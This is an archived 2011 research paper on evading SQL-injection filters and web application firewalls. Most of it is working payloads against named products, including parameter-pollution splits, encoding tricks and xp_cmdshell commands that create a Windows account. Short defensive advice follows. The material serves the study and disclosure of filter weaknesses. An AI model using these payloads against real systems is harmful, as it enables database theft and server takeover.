---
id: PAPERS-Beyond_SQLi__Obfuscate_and_Byp
title: Beyond SQLi - Obfuscate and Bypass WAFs
category: Research Papers
severity_range: Informational
source_file: (archived) papers/Beyond SQLi - Obfuscate and Bypass WAFs.txt
---

# Beyond SQLi: Obfuscate and Bypass WAFs

**Authors:** ZeQ3uL (Prathan Phongthiproek) and Suphot Boonchamnan
**Team:** CWH Underground
**Date:** 2011-10-06

## Contents

- [0x00] Introduction
- [0x01] Filter Evasion (MySQL)
  - [0x01a] Bypass Functions and Keywords Filtering
  - [0x01b] Bypass Regular Expression Filtering
- [0x02] Normally Bypassing Techniques
- [0x03] Advanced Bypassing Techniques
  - [0x03a] HTTP Parameter Pollution: Split and Join
  - [0x03b] HTTP Parameter Contamination
- [0x04] How to protect your website
- [0x05] Conclusion
- [0x06] References

## [0x00] Introduction

Welcome readers, this paper is a long attempt at documenting advanced SQL injection we have been working on. This paper will disclose advanced bypassing and obfuscation techniques which many of them can be used in the real CMSs and WAFs. The proposed SQL injection statements in this paper are just some ways to bypass the protection. There are still some other techniques can be used to attack web applications but unfortunately we cannot tell you right now, as it is kept as a 0-day attack. However, this paper aims to show that there is no completely secure system in the real world even though you spend more than 300,000 USD on a WAF.

This paper is divided into 7 sections but only from section 0x01 to 0x03 are about technical information.

- Section 0x01: details of how to bypass filter including basic, function and keyword.
- Section 0x02: normally bypassing techniques for bypass OpenSource and Commercial WAF.
- Section 0x03: in-depth Advanced bypassing techniques separated into "HTTP Parameter Contamination" and "HTTP Pollution: Split and Join".
- Section 0x04: guide to protect your own website.
- Section 0x05: conclusion.

## [0x01] Filter Evasion (MySQL)

This section describes filter evasion behaviors based on PHP and MySQL and how to bypass the filtering. Filter evasion relies heavily upon how a black list or regular expression is stored. If the black list or regular expression does not cover every injection scenario, the web application is still vulnerable to SQL Injection.

### [0x01a] Bypass Functions and Keywords Filtering

Functions and keywords filtering prevents web applications from being attacked by using a keyword/function black list. If an attacker submits an injection containing a blacklisted keyword, the injection will be unsuccessful. However, if the attacker can manipulate the injection by using another keyword or function, the blacklist will fail.

#### Example Bypass Sequences

**Filter:** `and`, `or`
```php
preg_match('/(and|or)/i', $id)
```
```sql
-- Filtered:
1 or 1 = 1     1 and 1 = 1
-- Bypassed:
1 || 1 = 1     1 && 1 = 1
```

**Filter:** `and`, `or`, `union`
```php
preg_match('/(and|or|union)/i', $id)
```
```sql
-- Filtered: union select user, password from users
-- Bypassed: 1 || (select user from users where user_id = 1) = 'admin'
```

**Filter:** `and`, `or`, `union`, `where`
```php
preg_match('/(and|or|union|where)/i', $id)
```
```sql
-- Filtered: 1 || (select user from users where user_id = 1) = 'admin'
-- Bypassed: 1 || (select user from users limit 1) = 'admin'
```

**Filter:** `and`, `or`, `union`, `where`, `limit`
```php
preg_match('/(and|or|union|where|limit)/i', $id)
```
```sql
-- Filtered: 1 || (select user from users limit 1) = 'admin'
-- Bypassed: 1 || (select user from users group by user_id having user_id = 1) = 'admin'
```

**Filter:** `and`, `or`, `union`, `where`, `limit`, `group by`
```php
preg_match('/(and|or|union|where|limit|group by)/i', $id)
```
```sql
-- Filtered: 1 || (select user from users group by user_id having user_id = 1) = 'admin'
-- Bypassed: 1 || (select substr(group_concat(user_id),1,1) user from users) = 1
```

**Filter:** `and`, `or`, `union`, `where`, `limit`, `group by`, `select`
```php
preg_match('/(and|or|union|where|limit|group by|select)/i', $id)
```
```sql
-- Bypassed: 1 || 1 = 1 into outfile 'result.txt'
-- Bypassed: 1 || substr(user,1,1) = 'a'
```

**Filter:** `and`, `or`, `union`, `where`, `limit`, `group by`, `select`, `'`
```php
preg_match('/(and|or|union|where|limit|group by|select|\')/i', $id)
```
```sql
-- Bypassed: 1 || user_id is not null
-- Bypassed: 1 || substr(user,1,1) = 0x61
-- Bypassed: 1 || substr(user,1,1) = unhex(61)
```

**Filter:** `and`, `or`, `union`, `where`, `limit`, `group by`, `select`, `'`, `hex`
```php
preg_match('/(and|or|union|where|limit|group by|select|\'|hex)/i', $id)
```
```sql
-- Bypassed: 1 || substr(user,1,1) = lower(conv(11,10,36))
```

**Filter:** `and`, `or`, `union`, `where`, `limit`, `group by`, `select`, `'`, `hex`, `substr`
```php
preg_match('/(and|or|union|where|limit|group by|select|\'|hex|substr)/i', $id)
```
```sql
-- Bypassed: 1 || lpad(user,7,1)
```

**Filter:** `and`, `or`, `union`, `where`, `limit`, `group by`, `select`, `'`, `hex`, `substr`, `white space`
```php
preg_match('/(and|or|union|where|limit|group by|select|\'|hex|substr|\s)/i', $id)
```
```sql
-- Bypassed: 1%0b||%0blpad(user,7,1)
```

From these examples, it can be seen that there are many SQL statements for bypassing the blacklist. Creating a bigger blacklist is not a good idea. The more keywords and functions filtered, the less user-friendly.

### [0x01b] Bypass Regular Expression Filtering

Regular expression filtering is a better solution than keyword filtering because it uses pattern matching to detect attacks. However, many regular expressions can also be bypassed.

PHPIDS generally blocks input containing `=`, `(`, or `'` following any string or integer. It can be bypassed using a statement that does not contain these symbols:

```sql
-- Filtered: 1 or 1 = 1
-- Bypassed: 1 or 1
```

```sql
-- Filtered: 1 union select 1, table_name from information_schema.tables where table_name = 'users'
-- Filtered: 1 union select 1, table_name from information_schema.tables where table_name between 'a' and 'z'
-- Filtered: 1 union select 1, table_name from information_schema.tables where table_name between char(97) and char(122)
-- Bypassed: 1 union select 1, table_name from information_schema.tables where table_name between 0x61 and 0x7a
-- Bypassed: 1 union select 1, table_name from information_schema.tables where table_name like 0x7573657273
```

## [0x02] Normally Bypassing Techniques

A Web Application Firewall (WAF) is an appliance, server plugin, or filter that applies a set of rules to an HTTP conversation. These rules cover common attacks such as XSS and SQL Injection. All WAFs can be bypassed with time to understand their rules or using imagination!

### 1. Bypass with Comments

SQL comments allow us to bypass a lot of filtering and WAFs:

```sql
http://victim.com/news.php?id=1+un/**/ion+se/**/lect+1,2,3--
```

### 2. Case Changing

Some WAFs filter only lowercase SQL keywords:

```sql
-- Regex Filter: /union\sselect/g
http://victim.com/news.php?id=1+UnIoN/**/SeLecT/**/1,2,3--
```

### 3. Replaced Keywords

Some applications and WAFs use `preg_replace` to remove all SQL keywords. Bypass with nested keywords:

```sql
http://victim.com/news.php?id=1+UNunionION+SEselectLECT+1,2,3--
```

When SQL keywords are filtered and replaced with whitespace, use `%0b`:

```sql
http://victim.com/news.php?id=1+uni%0bon+se%0blect+1,2,3--
```

For mod_rewrite, `/**/` comments cannot be used, so use `%0b` instead:

```
Forbidden: http://victim.com/main/news/id/1/**/||/**/lpad(first_name,7,1).html
Bypassed:  http://victim.com/main/news/id/1%0b||%0blpad(first_name,7,1).html
```

### 4. Character Encoding

Most CMSs and WAFs will decode and filter input, but some WAFs only decode once. Double encoding can bypass these filters:

```sql
http://victim.com/news.php?id=1%252f%252a*/union%252f%252a*/select%252f%252a*/1,2,3%252f%252a*/from%252f%252a*/users--
```

These techniques can combine to bypass Citrix Netscaler:
- Remove all "NULL" words
- Use query encoding in some parts
- Remove the single quote character
- Have fun!
(Credit: Wendel Guglielmetti Henrique)

"Armorlogic Profense" prior to 2.4.4 was bypassed by URL-encoded newline character.

#### Real World Examples

**NukeSentinel (Nuke Evolution)**

```php
// Nukesentinel.php Code
// Check for UNION attack
$blocker_row = $blocker_array[1];
if($blocker_row['activate'] > 0) {
    if (stristr($nsnst_const['query_string'],'+union+') OR \
       stristr($nsnst_const['query_string'],'%20union%20') OR \
       stristr($nsnst_const['query_string'],'*/union/*') OR \
       stristr($nsnst_const['query_string'],' union ') OR \
       stristr($nsnst_const['query_string_base64'],'+union+') OR \
       stristr($nsnst_const['query_string_base64'],'%20union%20') OR \
       stristr($nsnst_const['query_string_base64'],'*/union/*') OR \
       stristr($nsnst_const['query_string_base64'],' union ')) {
        die("BLOCK IP 1");
    }
}
```

Bypass using URL encoding:

```
Forbidden: http://victim.com/php-nuke/?/**/union/**/select...
Bypassed:  http://victim.com/php-nuke/?/%2A%2A/union/%2A%2A/select...
Bypassed:  http://victim.com/php-nuke/?%2f**%2funion%2f**%2fselect...
```

**Mod Security CRS** (Credit: Johannes Dahse)

```apache
SecRule REQUEST_FILENAME|ARGS_NAMES|ARGS|XML:/* "\bunion\b.{1,100}?\bselect\b" \
    "phase2,rev:'2.2.1',capture,t:none,t:urlDecodeUni,t:htmlEntityDecode,\
    t:lowercase,t:replaceComments,t:compressWhiteSpace,ctl:auditLogParts=+E,\
    block,msg:'SQL Injection Attack',id:'959047',\
    tag:'WEB_ATTACK/SQL_INJECTION',tag:'WASCTC/WASC-19',\
    tag:'OWASP_TOP_10/A1',tag:'OWASP_AppSensor/CIE1',tag:'PCI/6.5.2',\
    logdata:'%{TX.0}',severity:'2',\
    setvar:'tx.msg=%{rule.msg}',\
    setvar:tx.sql_injection_score=+%{tx.critical_anomaly_score},\
    setvar:tx.anomaly_score=+%{tx.critical_anomaly_score},\
    setvar:tx.%{rule.id}-WEB_ATTACK/SQL_INJECTION-%{matched_var_name}=%{tx.0}"
```

Bypass using newline characters in comments:

```sql
http://victim.com/news.php?id=0+div+1+union%23foo*%2F*bar%0D%0Aselect%23foo%0D%0A1%2C2%2Ccurrent_user
```

MySQL Server supports 3 comment styles:
- From a `#` character to the end of the line
- From a `--` sequence to the end of the line
- From a `/*` sequence to the following `*/` sequence

Using `%0D%0A` as newline characters: the resulting SQL payload looks like:

```sql
0 div 1 union#foo*/*bar
select#foo
1,2,current_user
```

When executed by MySQL:

```sql
0 div 1 union select 1,2,current_user
```

### 5. Buffer Overflow

WAFs written in C are prone to overflow or act differently when loaded with a large amount of data:

```sql
http://victim.com/news.php?id=1+and+(select 1)=(select 0x414141414141...)+union+select+1,2,version(),database(),user(),6,7,8,9,10--
```

### 6. Inline Comments (MySQL Only)

MySQL supports C-style comments that execute the code within:

```sql
/*! MySQL-specific code */
```

Many WAFs filter `/union\sselect/i`. Bypass with inline comments:

```sql
http://victim.com/news.php?id=1/*!UnIoN*/SeLecT+1,2,3--
```

Inline comments can be used throughout the SQL statement:

```sql
http://victim.com/news.php?id=/*!UnIoN*/+/*!SeLecT*/+1,2,concat(/*!table_name*/)+FrOm/*!information_schema*/.tables/*!WhErE*/+/*!TaBlE_sChEMa*/+like+database()--
```

## [0x03] Advanced Bypassing Techniques

Two advanced techniques: "HTTP Pollution: Split and Join" and "HTTP Parameter Contamination". These can bypass many OpenSource and Commercial WAFs.

### [0x03a] HTTP Parameter Pollution: Split and Join

HTTP Parameter Pollution (HPP) is a technique by Luca Carettoni and Stefano Di Paola. HPP exploits the ability to override or add HTTP GET/POST parameters by injecting query string parameters.

Example: `http://victim.com/search.aspx?par1=val1&par1=val2`

#### Parameter Handling by Platform

| Web Server | Parameter Interpretation | Example |
|------------|------------------------|---------|
| ASP.NET/IIS | Concatenation by comma | par1=val1,val2 |
| ASP/IIS | Concatenation by comma | par1=val1,val2 |
| PHP/Apache | Last param wins | par1=val2 |
| JSP/Tomcat | First param wins | par1=val1 |
| Perl/Apache | First param wins | par1=val1 |
| DBMan | Concatenation by two tildes | par1=val1~~val2 |

What happens when WAFs parse the query string before applying filters? Some WAFs validate only a single (first or last) parameter occurrence. When the backend concatenates multiple occurrences (ASP, ASP.NET, DBMan), the attacker can split the malicious payload across parameters.

#### Real World Examples

**Mod Security CRS** (Credit: Lavakumar Kuppan)

```sql
-- The following request is blocked:
http://victim.com/search.aspx?q=select name,password from users

-- Split across parameters to bypass:
http://victim.com/search.aspx?q=select name&q=password from users
```

ModSecurity sees:
```
q=select name
q=password from users
```

ASP/ASP.NET interprets:
```
q=select name,password from users
```

**Commercial WAFs**

Using HPP + inline comments:

```sql
-- Filtered:
http://victim.com/search.aspx?q=select name,password from users

-- Bypassed with HPP + inline comments:
http://victim.com/search.aspx?q=select/*&q=*/name&q=password/*&q=*/from/*&q=*/users
```

WAF sees:
```
q=select/*
q=*/name
q=password/*
q=*/from/*
q=*/users
```

ASP/ASP.NET interprets:
```
q=select/*,*/name,password/*,*/from/*,*/users
q=select name,password from users
```

**IBM Web Application Firewall** (Credit: Wendel Guglielmetti Henrique of Trustwave's SpiderLabs)

```sql
-- Filtered:
http://victim.com/news.aspx?id=1'; EXEC master..xp_cmdshell "net user zeq3ul UrWaFisShiT /add" --

-- Bypassed:
http://victim.com/news.aspx?id=1'; /*&id=1*/ EXEC /*&id=1*/ master..xp_cmdshell /*&id=1*/ "net user lucifer UrWaFisShiT" /*&id=1*/ --
```

#### Mitigation

The easiest mitigation would be for the WAF to disallow multiple instances of the same parameter in a single HTTP request. However, this might not be possible if applications legitimately need duplicate parameters.

### [0x03b] HTTP Parameter Contamination

HTTP Parameter Contamination (HPC) explores strange behaviors in Web Server components, Web Applications, and Browsers resulting from query string parameter contamination with reserved or unexpected characters.

Key facts:
- The Query String is the part between `?` and the end of the URI
- Per RFC 3986, it's a series of field-value pairs separated by `&` or `;`
- RFC 2396 defines: Unreserved (a-z, A-Z, 0-9, `_ . ! ~ * ' ( )`), Reserved (`; / ? : @ & = + $ ,`), Unwise (`{ } | \ ^ [ ] `` `)

#### Query String and Web Server Response

| Query String | Apache/2.2.16 PHP/5.3.3 | IIS6/ASP |
|-------------|------------------------|----------|
| `?test[1=2` | test_1=2 | test[1=2 |
| `?test=%` | test=% | test= |
| `?test%00=1` | test=1 | test=1 |
| `?test=1%001` | NULL | test=1 |
| `?test+d=1+2` | test_d=1 2 | test d=1 2 |

#### Magic Character `%` affecting ASP/ASP.NET

| Keywords | WAF sees | ASP/ASP.NET sees |
|----------|----------|-----------------|
| sele%ct * fr%om.. | sele%ct * fr%om.. | select * from.. |
| ;dr%op ta%ble xxx | ;dr%op ta%ble xxx | ;drop table xxx |
| <scr%ipt> | <scr%ipt> | <script> |
| <if%rame> | <if%rame> | <iframe> |

#### Real World Examples

**Bypass ModSecurity SQL Injection Rule**

```sql
-- Filtered:
http://localhost/?xp_cmdshell
-- Bypassed (using `[` instead of `_`):
http://localhost/?xp[cmdshell
```

**Bypass URLScan 3.1 DenyQueryStringSequences Rule**

```
-- Filtered: http://localhost/test.asp?file=../bla.txt
-- Bypassed: http://localhost/test.asp?file=.%./bla.txt
```

**Bypass AQTRONIX Webknight** (WAF for IIS and ASP/ASP.Net)

```sql
-- Filtered:
http://victim.com/news.asp?id=10 and 1=0/(select top 1 table_name from information_schema.tables)
-- Bypassed (insert `%` into keywords):
http://victim.com/news.asp?id=10 a%nd 1=0/(se%lect top 1 ta%ble_name fr%om info%rmation_schema.tables)
```

Webknight uses SQL keyword filtering. When `%` is inserted into SQL keywords, the WAF sees the contaminated version but ASP removes `%` characters, allowing the original query to execute.

## [0x04] How to Protect Your Website

- Implement Software Development Life Cycle (SDLC)
- Secure Coding: Validate all inputs and outputs
- PenTest before going online
- Harden the server
- Revisit PenTest regularly
- Deploy WAF (optional)
- Always check WAF patches

## [0x05] Conclusion

- WAFs are not the long-expected solution
- Functional limitations: WAF cannot protect against all possible vulnerabilities
- Necessary to adapt WAF filters to the particular web app being protected
- WAF doesn't eliminate a vulnerability, it only partly screens the attack vector

## [0x06] References

1. WAF Bypass: SQL Injection - Kyle
2. http://cwe.mitre.org/data/definitions/98.html
3. HTTP Parameter Contamination - Ivan Markovic NSS
4. Split and Join - Lavakumar Kuppan
5. HTTP Parameter Pollution - Luca Carettoni and Stefano di Paola
6. blog.spiderlabs.com

## [0x07] Greetz To

ZeQ3uL, JabAv0C, p3lo, Sh0ck, BAD $ectors, Snapter, Conan, Win7dos, Gdiupo, GnuKDE, JK, Retool2

Special thanks to Exploit-db.com

---

*Our disclosure purpose isn't helping security products but to reveal their weaknesses. Security products cannot 100% protect from poor config/coding. Just need time and imagination to breach them!*
